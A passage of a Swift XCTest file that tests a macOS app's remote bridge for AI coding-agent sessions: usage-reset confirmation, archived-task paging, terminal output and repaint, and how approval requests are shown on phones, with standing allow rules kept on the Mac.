import AppKit
import Foundation
import ImageIO
import IOSurface
@preconcurrency import SwiftTerm
import XCTest
@testable import NativeHarnessClient
@testable import YardletAgentTools
@testable import YardletRemote

@MainActor
final class RemoteBridgeTests: XCTestCase {
    func testSnapshotCachesAntigravitySteeringAndPublishesBackgroundChanges() async throws {
        let defaults = try XCTUnwrap(SnapshotDefaults(suiteName: testDefaultsSuite("RemoteSnapshot")))
        let tasks = (0..<32).map { index in
            SessionRecord(harness: .antigravityCLI, workspaceURL: URL(filePath: "/tmp/remote-snapshot"),
                runtimeExecutableURL: URL(filePath: "/tmp/agy"), title: "Task \(index)")
        }
        defaults.set(false, forKey: AntigravityLiveSteer.preferenceKey)
        let model = AppModel(store: SessionStore(sessions: tasks, repository: InMemorySessionRepository(sessions: tasks)),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false),
            preferences: defaults, restoresIndexOnLaunch: false)
        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        let initialReads = defaults.mainThreadReads
        let first = bridge.snapshot()
        XCTAssertEqual(first.tasks.count, tasks.count)
        XCTAssertTrue(first.tasks.allSatisfy { $0.steers == nil })
        XCTAssertEqual(bridge.snapshot().tasks, first.tasks)
        XCTAssertEqual(defaults.mainThreadReads, initialReads)

        nonisolated(unsafe) let backgroundDefaults = defaults
        await Task.detached {
            backgroundDefaults.set(true, forKey: AntigravityLiveSteer.preferenceKey)
        }.value
        try await waitUntil {
            let latest = bridge.snapshot()
            return signals.changes.contains(.tasks) && latest.tasks.allSatisfy { $0.steers == true }
        }
        XCTAssertEqual(defaults.mainThreadReads, initialReads)
        await model.shutdown()
    }

    private final class SnapshotDefaults: UserDefaults {
        private let lock = NSLock()
        private var reads = 0
        var mainThreadReads: Int { lock.withLock { reads } }

        override func bool(forKey key: String) -> Bool {
            if key == AntigravityLiveSteer.preferenceKey, Thread.isMainThread { lock.withLock { reads += 1 } }
            return super.bool(forKey: key)
        }
    }

    func testBankedResetRequiresConfirmationAndDoesNotRepeatAnAnsweredToken() async throws {
        let task = SessionRecord(harness: .codex, workspaceURL: URL(filePath: "/tmp/reset-fixture"),
            runtimeExecutableURL: URL(filePath: "/tmp/codex"), title: "Reset")
        let noLimit = SessionRecord(harness: .codex, workspaceURL: task.workspaceURL,
            runtimeExecutableURL: task.runtimeExecutableURL, title: "Already continued")
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteReset")))
        let model = AppModel(store: SessionStore(sessions: [task, noLimit], repository: InMemorySessionRepository(sessions: [task, noLimit])),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false),
            initialTranscripts: [task.id: [TranscriptEntry(content: .user(text: "Continue")),
                TranscriptEntry(content: .usageLimit(HarnessRateLimit(status: .rejected, usedFraction: 1)))]],
            restoresIndexOnLaunch: false)
        defer { Task { await model.shutdown() } }
        model.connections.publishDefaults([HarnessAccountSnapshot(id: "codex", harness: .codex, providerID: nil,
            state: .signedIn, accountLabel: "fixture@example.test", detail: "", credentialOwner: "", checkedAt: Date(),
            usage: [], usageResets: AccountUsageResets(availableCount: 2), canLogin: false, canLogout: false)])
        let bridge = AppModelRemoteBridge(model: model)
        let account = model.connections.choice(for: .codex, connection: nil)
        bridge.resetOffers[task.id] = RemoteResetOffer(token: "confirmation", account: account.id,
            createdAt: Date(), count: 2, resetID: nil)
        var calls = 0
        model.connections.usageResetRunner = { _, _, _ in calls += 1; return .reset }
        bridge.resetOffers[noLimit.id] = RemoteResetOffer(token: "stale-card", account: account.id,
            createdAt: Date(), count: 2, resetID: nil)
        let stale = await bridge.usageReset(taskID: noLimit.id.uuidString, token: "stale-card", confirmed: true)
        if case let .failure(error) = stale { XCTAssertEqual(error.code, .notAllowed) } else { XCTFail("The card no longer offers a reset") }
        XCTAssertEqual(calls, 0)
        let refused = await bridge.usageReset(taskID: task.id.uuidString, token: "confirmation", confirmed: false)
        if case let .failure(error) = refused { XCTAssertEqual(error.code, .notAllowed) } else { XCTFail("Confirmation required") }
        let first = try await bridge.usageReset(taskID: task.id.uuidString, token: "confirmation", confirmed: true).get()
        let replay = try await bridge.usageReset(taskID: task.id.uuidString, token: "confirmation", confirmed: true).get()
        XCTAssertEqual(first, replay)
        XCTAssertEqual(calls, 1, "A lost response cannot consume another banked reset")
        XCTAssertEqual(first.state, "reset")
        for request in [RemoteRequest.usageReset(taskID: task.id.uuidString),
                        .useUsageReset(taskID: task.id.uuidString, token: "confirmation", confirmed: true)] {
            XCTAssertNil(request.requiredPermission)
            XCTAssertEqual(request.taskID, task.id.uuidString)
        }
        XCTAssertTrue(RemoteRequest.useUsageReset(taskID: "task", token: "confirmation", confirmed: true).isCommand)
    }

    func testArchivedTasksArePagedAndRestoredWithoutAttachingAProvider() async throws {
        let records = (0..<101).map { index in
            SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/archive-fixture"),
                runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Archived \(index)",
                updatedAt: Date(timeIntervalSince1970: Double(index)))
        }
        let hidden = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/hidden-archive-fixture"),
            runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Hidden", updatedAt: Date(timeIntervalSince1970: 50.5))
        let starter = UUID()
        let started = SessionRecord(harness: .codex, workspaceURL: URL(filePath: "/tmp/archive-fixture"),
            runtimeExecutableURL: URL(filePath: "/tmp/codex"), title: "Started", updatedAt: Date(timeIntervalSince1970: 200),
            parentTaskID: starter)
        let model = try Self.model(sessions: [], transcripts: [:], archived: records + [hidden, started])
        let hiddenProject = model.projects.ensureProject(forRoot: hidden.workspaceURL)
        model.projects.hide(hiddenProject.id)
        let bridge = AppModelRemoteBridge(model: model)
        XCTAssertTrue(bridge.snapshot().tasks.isEmpty)
        let first = try await bridge.archivedTasks(cursor: nil).get()
        XCTAssertEqual(first.tasks.count, 100)
        let cursor = try XCTUnwrap(first.cursor)
        let second = try await bridge.archivedTasks(cursor: cursor).get()
        XCTAssertEqual(second.tasks.count, 2)
        XCTAssertNil(second.cursor)
        XCTAssertEqual(Set((first.tasks + second.tasks).map { $0.task.id }).count, 102)
        let startedRow = try XCTUnwrap((first.tasks + second.tasks).first { $0.task.id == started.id.uuidString })
        XCTAssertEqual(startedRow.task.parentTaskId, starter.uuidString)
        let mirrored = RemoteSidebarMirror(hostID: "host", projects: [], tasks: [startedRow.task])
        XCTAssertEqual(mirrored.sessions.first?.startedFromTaskID, starter)
        let hiddenRestore = await bridge.perform(.taskAction(taskID: hidden.id.uuidString, action: .init(.unarchive)))
        XCTAssertEqual(hiddenRestore?.code, .notFound, "A hidden project's archived task is neither listed nor restored")
        XCTAssertTrue(try XCTUnwrap(model.projects.project(id: hiddenProject.id)).isHidden)
        XCTAssertFalse(RemoteJSON.string(first.tasks).contains("/tmp/"))
        let restored = await bridge.perform(.taskAction(taskID: cursor, action: .init(.unarchive)))
        XCTAssertNil(restored)
        XCTAssertTrue(model.store.sessions.contains { $0.id.uuidString == cursor })
        XCTAssertFalse(model.isAttached(try XCTUnwrap(UUID(uuidString: cursor))))
        guard case let .failure(error) = await bridge.archivedTasks(cursor: cursor) else {
            return XCTFail("A removed cursor must not silently skip records")
        }
        XCTAssertEqual(error.code, .invalidCursor)
        await model.shutdown()
    }

    func testSidebarActionsResolveHostRecordsAndRejectUnconfirmedDeletion() async throws {
        let folder = URL(filePath: "/tmp/remote-actions")
        let first = SessionRecord(harness: .claudeCode, workspaceURL: folder,
            runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "First")
        let second = SessionRecord(harness: .claudeCode, workspaceURL: folder,
            runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Second")
        let model = try Self.model(sessions: [first, second], transcripts: [:])
        let bridge = AppModelRemoteBridge(model: model)
        XCTAssertTrue(bridge.snapshot().taskActions)
        let renamed = await bridge.perform(.taskAction(taskID: first.id.uuidString, action: .init(.rename, value: "Renamed")))
        XCTAssertNil(renamed)
        XCTAssertEqual(model.store.sessions.first { $0.id == first.id }?.title, "Renamed")
        let unread = await bridge.perform(.taskAction(taskID: first.id.uuidString, action: .init(.markUnread)))
        XCTAssertNil(unread)
        XCTAssertTrue(try XCTUnwrap(model.store.sessions.first { $0.id == first.id }).hasUnreadUpdate)
        let nested = await bridge.perform(.taskAction(taskID: second.id.uuidString, action: .init(.nest, value: first.id.uuidString)))
        XCTAssertNil(nested)
        let cycle = await bridge.perform(.taskAction(taskID: first.id.uuidString, action: .init(.nest, value: second.id.uuidString)))
        XCTAssertEqual(cycle?.code, .notAllowed)
        let refused = await bridge.perform(.taskAction(taskID: first.id.uuidString, action: .init(.delete)))
        XCTAssertEqual(refused?.code, .notAllowed)
        XCTAssertTrue(model.store.sessions.contains { $0.id == first.id })
        let removed = await bridge.perform(.taskAction(taskID: first.id.uuidString, action: .init(.delete, confirmed: true)))
        XCTAssertNil(removed)
        XCTAssertFalse(model.store.sessions.contains { $0.id == first.id })
        let stale = await bridge.perform(.taskAction(taskID: first.id.uuidString, action: .init(.rename, value: "Stale")))
        XCTAssertEqual(stale?.code, .notFound)
    }

    func testAShellsExitStatusIsReadOnceItIsReady() async throws {
        var shell: pid_t = 0
        let arguments = [strdup("/bin/sh"), strdup("-c"), strdup("sleep 0.3; exit 7"), nil]
        defer { arguments.forEach { free($0) } }
        XCTAssertEqual(posix_spawn(&shell, "/bin/sh", nil, nil, arguments, environ), 0)
        XCTAssertEqual(TerminalExitStatus.read(processID: shell, reported: 0), .notReady)
        XCTAssertEqual(TerminalExitStatus.read(processID: shell, reported: 9 << 8), .known(9 << 8), "Only a 0 is in doubt")
        var status = TerminalExitStatus.notReady
        try await waitUntil {
            status = TerminalExitStatus.read(processID: shell, reported: 0)
            return status != .notReady
        }
        XCTAssertEqual(status, .known(7 << 8))
        XCTAssertEqual(TerminalExitStatus.read(processID: shell, reported: 0), .known(0), "The shell is reaped once")
    }

    func testARepaintDrawsTheHostsScreenOnARendererThatShowedItBefore() {
        final class Probe: TerminalDelegate {
            lazy var terminal: Terminal = {
                var options = TerminalOptions.default
                options.scrollback = 100
                let terminal = Terminal(delegate: self, options: options)
                terminal.resize(cols: 30, rows: 6)
                return terminal
            }()
            func send(source: Terminal, data: ArraySlice<UInt8>) {}
        }
        for alternate in [false, true] {
            let host = Probe()
            host.terminal.feed(text: String(repeating: "earlier line\r\n", count: 10))
            if alternate { host.terminal.feed(text: "\u{1b}[?1049h") }
            host.terminal.feed(text: "\u{1b}[38;2;12;34;56;48;5;200;1;3m한글 👩🏽‍💻 é\u{1b}[0m\r\n\u{1b}[4:3m\u{1b}[58;5;9mwavy\u{1b}[0m")
            host.terminal.feed(text: "\u{1b}[2;5r\u{1b}[44m  \u{1b}[0m\u{1b}[6;30Hz\u{1b}[3;7H\u{1b}[7m")
            host.terminal.feed(text: "\u{1b}[?1h\u{1b}[?2004h\u{1b}[=3u")
            let expected = (0..<host.terminal.rows).map { row in
                (0..<host.terminal.cols).compactMap { host.terminal.getCharData(col: $0, row: row) }
            }
            if !alternate { host.terminal.buffer.yDisp = 0 }
            let renderer = Probe()
            renderer.terminal.feed(text: "\u{1b}[?1049h\u{1b}[31mstale picture\u{1b}[?2004h\u{1b}[?1h\u{1b}[?1049l\r\nscrollback" + String(repeating: "\r\n", count: 8))
            renderer.terminal.feed(byteArray: Array(TerminalRepaint.bytes(of: host.terminal, cursorHidden: false)))
            for row in 0..<host.terminal.rows {
                for column in 0..<host.terminal.cols {
                    let expected = expected[row][column]
                    guard let shown = renderer.terminal.getCharData(col: column, row: row) else { return XCTFail("Missing cell") }
                    let a = host.terminal.getCharacter(for: expected), b = renderer.terminal.getCharacter(for: shown)
                    XCTAssertEqual(a == "\0" ? " " : a, b == "\0" ? " " : b, "Cell \(column),\(row)")
                    XCTAssertEqual(expected.attribute, shown.attribute, "Pen at \(column),\(row)")
                    XCTAssertEqual(expected.width, shown.width, "Width at \(column),\(row)")
                }
            }
            XCTAssertEqual(renderer.terminal.getCursorLocation().x, host.terminal.getCursorLocation().x)
            XCTAssertEqual(renderer.terminal.getCursorLocation().y, host.terminal.getCursorLocation().y)
            XCTAssertEqual(renderer.terminal.currentAttribute, host.terminal.currentAttribute)
            XCTAssertEqual(renderer.terminal.buffer.scrollTop, 1)
            XCTAssertEqual(renderer.terminal.buffer.scrollBottom, 4)
            XCTAssertEqual(renderer.terminal.isCurrentBufferAlternate, alternate)
            XCTAssertTrue(renderer.terminal.applicationCursor)
            XCTAssertTrue(renderer.terminal.bracketedPasteMode)
            XCTAssertEqual(renderer.terminal.keyboardEnhancementFlags, host.terminal.keyboardEnhancementFlags)
            let text = String(decoding: renderer.terminal.getBufferAsData(kind: .normal), as: UTF8.self)
            XCTAssertFalse(text.contains("stale picture"))
            XCTAssertTrue(text.contains("scrollback"), "The renderer's own history above the screen stays")
        }
    }

    func testHeadlessTerminalBackpressurePreservesOutputBeforeExit() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-terminal-tail-\(UUID())")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder,
            runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Terminal output")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let bridge = AppModelRemoteBridge(model: model)
        bridge.terminals.launch = .isolatedZsh(in: folder)
        let permit = RemoteTerminalPermit()
        let sink = PausedTerminalSink()
        addTeardownBlock {
            await sink.resume()
            await bridge.closeTerminal(taskID: task.id.uuidString, terminalID: "tail")
            await model.shutdown()
        }
        let opened = await bridge.openTerminal(taskID: task.id.uuidString, terminalID: "tail", columns: 100, rows: 30,
            permit: permit) { update in await sink.accept(update) }
        XCTAssertNil(opened)
        let session = try XCTUnwrap(model.taskWorkspaces.loadedState(for: task.id)?.terminals.first)
        try await waitUntil { session.isAtPrompt && session.bufferText.contains("%") }
        let command = #"printf 'BEGIN_PAYLOAD\n'; printf '%1100000s' '' | tr ' ' x; printf '\nEND_PAYLOAD\n'; exit 7"# + "\r"
        let sent = await bridge.terminalInput(taskID: task.id.uuidString, terminalID: "tail", data: Data(command.utf8), permit: permit)
        XCTAssertNil(sent)
        try await waitUntil { await sink.isPaused }
        XCTAssertTrue(session.isRunning, "The PTY must wait for its consumer instead of dropping output or closing")
        await sink.resume()
        try await waitUntil { await sink.hasExited }
        let bytes = await sink.bytes
        let begin = try XCTUnwrap(bytes.range(of: Data("BEGIN_PAYLOAD\r\n".utf8)))
        let end = try XCTUnwrap(bytes.range(of: Data("\r\nEND_PAYLOAD\r\n".utf8)))
        let payload = bytes[begin.upperBound..<end.lowerBound]
        XCTAssertEqual(payload.count, 1_100_000)
        XCTAssertTrue(payload.allSatisfy { $0 == UInt8(ascii: "x") })
        let exitCode = await sink.exitCode
        XCTAssertEqual(exitCode, 7 << 8, "The exit follows EOF and every output chunk, as raw waitpid status")
        await bridge.closeTerminal(taskID: task.id.uuidString, terminalID: "tail")

        let stoppedPermit = RemoteTerminalPermit()
        let stoppedSink = PausedTerminalSink()
        await stoppedSink.resume()
        let again = await bridge.openTerminal(taskID: task.id.uuidString, terminalID: "stop", columns: 100, rows: 30,
            permit: stoppedPermit) { update in
                _ = await stoppedPermit.enqueue(update)
                await stoppedSink.accept(update)
            }
        XCTAssertNil(again)
        let stopped = try XCTUnwrap(model.taskWorkspaces.loadedState(for: task.id)?.terminals.first)
        defer { stoppedPermit.revoke(); stopped.end() }
        try await waitUntil { stopped.isAtPrompt && stopped.bufferText.contains("%") }
        _ = await bridge.terminalInput(taskID: task.id.uuidString, terminalID: "stop",
            data: Data((#"printf '%1100000s' '' | tr ' ' x"# + "\r").utf8), permit: stoppedPermit)
        try await waitUntil { stoppedPermit.isWaitingForCapacity }
        stopped.end()
        XCTAssertFalse(stoppedPermit.isValid)
        XCTAssertTrue(bridge.terminals.sessions.isEmpty)
        try await waitUntil { await stoppedSink.hasExited }
        await model.shutdown()
    }

    func testAClaudeTurnReadsAsTheTimelineDrawsIt() throws {
        let permission = PermissionRequest(
            id: "bash-1", title: "Bash", detail: "Run the migration tests", command: "swift test --filter Migration",
            actions: [
                PermissionRequestAction(id: "allow", label: "Allow", decision: .allow, kind: "allow_once"),
                PermissionRequestAction(id: "allow_always", label: "Always allow", decision: .allow, kind: "allow_always"),
                PermissionRequestAction(id: "deny", label: "Deny", decision: .deny, kind: "reject_once")
            ],
            toolCallID: "toolu-bash")
        let entries = [
            TranscriptEntry(content: .user(text: "Run the migration tests")),
            TranscriptEntry(content: .assistant(text: "Running them now.", isStreaming: false)),
            TranscriptEntry(content: .activity(HarnessActivity(
                id: "toolu-read", kind: "Read", title: "Read", input: #"{"file_path":"/tmp/remote-fixture/Sources/Migration.swift"}"#,
                output: "SECRET FILE CONTENTS"), state: .completed)),
            TranscriptEntry(content: .activity(HarnessActivity(
                id: "toolu-bash", kind: "Bash", title: "Bash",
                input: #"{"command":"swift test --filter Migration","description":"Run the migration tests"}"#), state: .running)),
            TranscriptEntry(content: .permission(permission, state: .pending))
        ]
        let presentation = TranscriptConversationProjection.presentation(
            from: entries, harness: .claudeCode, status: .waitingForApproval, latestTurnIsComplete: false)
        let conversation = RemoteConversationProjection.conversation(presentation, workspaceURL: URL(filePath: "/tmp/remote-fixture"))
        let turn = try XCTUnwrap(conversation.turns.last)
        XCTAssertEqual(turn.items.map(\.kind), [.user, .turn, .assistant, .activity, .activity, .approval])
        XCTAssertEqual(turn.items[0].text, "Run the migration tests")
        XCTAssertEqual(turn.items[1].status, "running")
        XCTAssertEqual(turn.items[2].role, "answer")
        XCTAssertNil(turn.items[2].inWork)
        let mac = presentation.turns.last!.work.compactMap { item -> String? in
            switch item.kind {
            case let .tool(tool):
                return ConversationLineWording.tool(tool, phase: item.phase, harness: .claudeCode,
                                                    workspaceURL: URL(filePath: "/tmp/remote-fixture")).text
            case let .command(command):
                return ConversationLineWording.command(command, phase: item.phase, harness: .claudeCode)
                    .map(\.text).joined(separator: ", ")
            default:
                return nil
            }
        }
        XCTAssertEqual(turn.items.filter { $0.kind == .activity }.map(\.title), mac)
        XCTAssertEqual(turn.items[4].status, "running")

        let request = turn.items[5]
        XCTAssertEqual(request.id, "req:bash-1")
        XCTAssertEqual(request.requestId, "bash-1")
        XCTAssertEqual(request.requestKind, "approval")
        XCTAssertEqual(request.status, "pending")
        XCTAssertEqual(request.command, "swift test --filter Migration")
        XCTAssertEqual(request.options, ["allowOnce", "deny"])
        XCTAssertEqual(request.moreOnMac, true, "Always allow stays on the Mac")
        XCTAssertNil(request.inWork)
        XCTAssertNil(request.truncated)
        func projected(_ count: Int, _ state: ConversationRequestState = .pending) throws -> RemoteItem {
            let long = PermissionRequest(id: "bash-2", title: "Bash", detail: nil, command: String(repeating: "x", count: count))
            let waiting = TranscriptConversationProjection.presentation(
                from: [TranscriptEntry(content: .user(text: "Go")), TranscriptEntry(content: .permission(long, state: .pending))],
                harness: .claudeCode, status: .waitingForApproval, latestTurnIsComplete: false)
            var request = try XCTUnwrap(waiting.turns.last?.requests.first)
            request.state = state
            return RemoteConversationProjection.request(request, turnID: "t", inWork: state != .pending)
        }
        let pending = try projected(5_000)
        XCTAssertEqual(pending.command?.count, 5_000)
        XCTAssertNil(pending.truncated)
        let tooLong = try projected(RemoteText.fullTextLimit + 10)
        XCTAssertEqual(tooLong.command?.count, RemoteText.fullTextLimit)
        XCTAssertEqual(tooLong.truncated, true)
        let answered = try projected(5_000, .allowed)
        XCTAssertEqual(answered.command?.count, RemoteText.commandLimit)
        XCTAssertEqual(answered.truncated, true)

        let json = RemoteJSON.string(RemoteEvent.items(turn.items))
        XCTAssertFalse(json.contains("SECRET FILE CONTENTS"))
        XCTAssertEqual(turn.items[1].workCount, 0, "nothing is folded while the calls run after what it said")
    }

    func testAnAllowedRequestBecomesTheCallsMarkAndTheTurnFolds() throws {
        let permission = PermissionRequest(id: "bash-1", title: "Bash", detail: nil, command: "ls", toolCallID: "toolu-bash")
        let entries = [
            TranscriptEntry(content: .user(text: "List the files")),
            TranscriptEntry(content: .activity(HarnessActivity(id: "toolu-bash", kind: "Bash", title: "Bash",
                                                                input: #"{"command":"ls"}"#), state: .completed)),
            TranscriptEntry(content: .permission(permission, state: .allowed)),
            TranscriptEntry(content: .assistant(text: "Two files.", isStreaming: false))
        ]
        let presentation = TranscriptConversationProjection.presentation(
            from: entries, harness: .claudeCode, status: .completed, latestTurnIsComplete: true)
        let turn = try XCTUnwrap(RemoteConversationProjection.conversation(presentation, workspaceURL: nil).turns.last)
        XCTAssertEqual(turn.items.map(\.kind), [.user, .turn, .activity, .assistant])
        XCTAssertEqual(turn.items[2].approved, true)
        XCTAssertEqual(turn.items[3].role, "answer")
        XCTAssertEqual(turn.items[1].foldsWork, presentation.turns.last?.foldsWork)
        XCTAssertEqual(turn.items[1].foldsWork, true)
    }

    func testQuestionsAndPlanReviewsAreAnsweredFromPhones() throws {
        let question = PermissionRequest(
            id: "question-1", title: "Question", detail: nil, command: nil,
            structured: .questions([PermissionQuestion(question: "Which layout?", options: [.init(label: "Grid"), .init(label: "List")],
                                                       allowsCustomAnswer: true)]))
        let plan = PermissionRequest(id: "plan-1", title: "Plan", detail: nil, command: nil, structured: .plan("1. Build"))
        for (request, kind, options) in [(question, "question", ["answer"]), (plan, "planReview", ["keepPlanning", "approvePlan"])] {
            let item = try XCTUnwrap(RemoteConversationProjection.conversation(Self.waiting(on: request), workspaceURL: nil)
                .turns.last?.items.last)
            XCTAssertEqual(item.requestKind, kind)
            XCTAssertEqual(item.options, options)
            XCTAssertNil(item.moreOnMac)
        }
        let asked = try XCTUnwrap(RemoteConversationProjection.conversation(Self.waiting(on: question), workspaceURL: nil)
            .turns.last?.items.last)
        XCTAssertEqual(asked.questions, ["Which layout?"])
        XCTAssertEqual(asked.questionSteps, [RemoteQuestionStep(id: "Which layout?", text: "Which layout?",
                                                                options: [.init(label: "Grid"), .init(label: "List")], custom: true,
                                                                skippable: true)])

        let pending = try XCTUnwrap(Self.waiting(on: question).turns.last?.requests.first)
        let steps = pending.form?.questionSteps ?? []
        let submit = try XCTUnwrap(pending.responses.first { $0.route == .structured })
        func route(_ answers: [RemoteQuestionAnswer]) -> ConversationRequestRoute? {
            AppModelRemoteBridge.formInput(answers, for: steps).flatMap { pending.route(for: submit, input: $0) }
        }
        XCTAssertEqual(route([RemoteQuestionAnswer(questionId: "Which layout?", options: ["Grid"])]),
                       .answer(.questions([PermissionQuestionAnswer(question: "Which layout?", selectedLabels: ["Grid"], customAnswer: nil)])))
        XCTAssertEqual(route([RemoteQuestionAnswer(questionId: "Which layout?", text: "Masonry")]),
                       .answer(.questions([PermissionQuestionAnswer(question: "Which layout?", selectedLabels: [], customAnswer: "Masonry")])))
        XCTAssertNil(route([RemoteQuestionAnswer(questionId: "Which layout?", options: ["Table"])]), "not one of its options")
        XCTAssertNil(route([RemoteQuestionAnswer(questionId: "Which layout?", options: ["Grid", "List"])]), "one answer only")
        XCTAssertEqual(route([RemoteQuestionAnswer(questionId: "Which layout?", skipped: true)]), .answer(.questions([])))
        XCTAssertNil(route([]), "unanswered")
    }

    private static func waiting(on request: PermissionRequest) -> ConversationPresentation {
        TranscriptConversationProjection.presentation(
            from: [TranscriptEntry(content: .user(text: "Go")), TranscriptEntry(content: .permission(request, state: .pending))],
            harness: .claudeCode, status: .waitingForApproval, latestTurnIsComplete: false)
    }

    func testAnswersCarryTheirKeysAndLinesTheirWords() throws {
        let offer = ClaudePermissionSuggestionOffer(
            action: PermissionRequestAction(id: ClaudePermissionSuggestions.ActionID.allowAlways,
                                            text: LocalizedText("Always allow in this project (saved to %@)",
                                                                .verbatim(".claude/settings.local.json")),
                                            decision: .allow, kind: ClaudePermissionSuggestions.ActionID.allowAlways),
            updates: [])
        let request = PermissionRequest(id: "bash-1", title: "Bash", detail: nil, command: "swift test",
                                        actions: ClaudePermissionSuggestions.actions(for: offer))
        let entries = [
            TranscriptEntry(content: .user(text: "Run the tests")),
            TranscriptEntry(content: .activity(HarnessActivity(id: "toolu-read", kind: "Read", title: "Read",
                                                                input: #"{"file_path":"/tmp/remote-fixture/Parser.swift"}"#),
                                               state: .completed)),
            TranscriptEntry(content: .permission(request, state: .pending))
        ]
        let presentation = TranscriptConversationProjection.presentation(
            from: entries, harness: .claudeCode, status: .waitingForApproval, latestTurnIsComplete: false)
        let turn = try XCTUnwrap(RemoteConversationProjection.conversation(presentation, workspaceURL: URL(filePath: "/tmp/remote-fixture"))
            .turns.last)
        let pending = try XCTUnwrap(turn.items.last { $0.kind == .approval })
        let choices = try XCTUnwrap(pending.choices)
        XCTAssertEqual(choices.map { $0.text?.key }, ["Deny", "Always allow in this project (saved to %@)", "Allow"])
        XCTAssertEqual(choices[1].text?.args, [RemoteLocalizedText(text: ".claude/settings.local.json")])
        let read = try XCTUnwrap(turn.items.first { $0.kind == .activity })
        let words = try XCTUnwrap(read.words?.first)
        XCTAssertEqual(words.verb, L10n.string("claude.read.done"))
        XCTAssertEqual(words.trailing, "Parser.swift")
        XCTAssertEqual(read.title, ConversationLineWords(leading: words.leading ?? "", verb: words.verb,
                                                         trailing: words.trailing ?? "").text)

        let korean: (String) -> String? = { key in
            let value = L10n.string(key, languageCode: "ko")
            return value == key ? nil : value
        }
        var english = choices[1]
        english.title = "Always allow in this project (saved to .claude/settings.local.json)"
        XCTAssertEqual(RemoteTurnProjection.title(of: english, lookup: korean), "이 프로젝트에서 항상 허용 (.claude/settings.local.json에 저장)")
        english.text = RemoteLocalizedText(key: "A key no catalog has")
        XCTAssertEqual(RemoteTurnProjection.title(of: english, lookup: korean), english.title)
        english.text = RemoteLocalizedText(key: "Always allow in this project (saved to %@)")
        XCTAssertEqual(RemoteTurnProjection.title(of: english, lookup: korean), english.title, "One argument short")
        XCTAssertEqual(LocalizedText.placeholderCount("Exit code %lld"), -1)
        XCTAssertEqual(LocalizedText.placeholderCount("%2$@ and %1$@, 100%%"), 2)
    }

    func testAPlainApprovalOffersAllowOnceTheSessionsAllowAndDenyAndAStandingRuleStaysOnTheMac() throws {
        func pending(_ actions: [PermissionRequestAction]) -> ConversationRequest? {
            let request = PermissionRequest(id: "r", title: "Run", detail: nil, command: "ls", actions: actions)
            let presentation = TranscriptConversationProjection.presentation(
                from: [TranscriptEntry(content: .user(text: "Go")), TranscriptEntry(content: .permission(request, state: .pending))],
                harness: .openCode, status: .waitingForApproval, latestTurnIsComplete: false)
            return presentation.turns.last?.requests.first
        }
        func answers(_ actions: [PermissionRequestAction]) -> [RemoteApprovalAnswer] {
            pending(actions).map(RemoteApprovalPolicy.answers(for:)) ?? []
        }
        XCTAssertEqual(answers([]), [.allowOnce, .deny])
        XCTAssertEqual(answers([
            PermissionRequestAction(id: "always", label: "Always", decision: .allow, kind: "allow_always"),
            PermissionRequestAction(id: "reject", label: "Reject", decision: .deny, kind: "reject_once")
        ]), [.deny], "Only a standing allow is offered, so allowing stays on the Mac")
        XCTAssertEqual(answers([
            PermissionRequestAction(id: "allow", label: "Allow", decision: .allow, kind: "allow_once"),
            PermissionRequestAction(id: "reject_always", label: "Never", decision: .deny, kind: "reject_always")
        ]), [.allowOnce], "A standing deny is a rule too")

        let session = [
            PermissionRequestAction(id: "allow", label: "Allow", decision: .allow, kind: "allow_once"),
            PermissionRequestAction(id: "allow_session", label: "Allow and switch to Accept edits mode for this session",
                                    decision: .allow, kind: "allow_session"),
            PermissionRequestAction(id: "deny", label: "Deny", decision: .deny, kind: "reject_once")
        ]
        XCTAssertEqual(answers(session), [.allowOnce, .allowForSession, .deny])
        let item = RemoteConversationProjection.request(try XCTUnwrap(pending(session)), turnID: "t", inWork: false)
        XCTAssertEqual(item.optionTitles?["allowForSession"], "Allow and switch to Accept edits mode for this session")
        XCTAssertNil(item.moreOnMac)
        let saved = [
            PermissionRequestAction(id: "allow", label: "Allow", decision: .allow, kind: "allow_once"),
            PermissionRequestAction(id: "allow_always", label: "Always allow in this project (saved to .claude/settings.local.json)",
                                    decision: .allow, kind: "allow_always"),
            PermissionRequestAction(id: "deny", label: "Deny", decision: .deny, kind: "reject_once")
        ]
        XCTAssertEqual(answers(saved), [.allowOnce, .deny])
        let kept = RemoteConversationProjection.request(try XCTUnwrap(pending(saved)), turnID: "t", inWork: false)
        XCTAssertEqual(kept.choices?.map(\.title), try XCTUnwrap(pending(saved)).responses.map(\.title))
        XCTAssertEqual(kept.choices?.filter { $0.standing == true }.map(\.title),
                       ["Always allow in this project (saved to .claude/settings.local.json)"])
        XCTAssertEqual(item.choices?.contains { $0.standing == true }, false, "Allow for session ends with the task")
        func beyondCall(_ actions: [PermissionRequestAction]) throws -> [String] {
            try XCTUnwrap(pending(actions)).responses.filter { RemoteApprovalPolicy.allowsBeyondCall($0.route) }.map(\.title)
        }
        XCTAssertEqual(try beyondCall(session), ["Allow and switch to Accept edits mode for this session"])
        XCTAssertEqual(try beyondCall(saved), ["Always allow in this project (saved to .claude/settings.local.json)"])
        XCTAssertTrue(RemoteApprovalPolicy.allowsBeyondCall(.codex(.command(.acceptForSession))))
        XCTAssertFalse(RemoteApprovalPolicy.allowsBeyondCall(.codex(.command(.accept))))
        XCTAssertTrue(RemoteApprovalPolicy.allowsBeyondCall(.codex(.permissions(permissions: .object([:]), scope: .session,
                                                                                strictAutoReview: nil))))
        XCTAssertFalse(RemoteApprovalPolicy.allowsBeyondCall(.codex(.permissions(permissions: .object([:]), scope: .turn,
                                                                                 strictAutoReview: nil))))
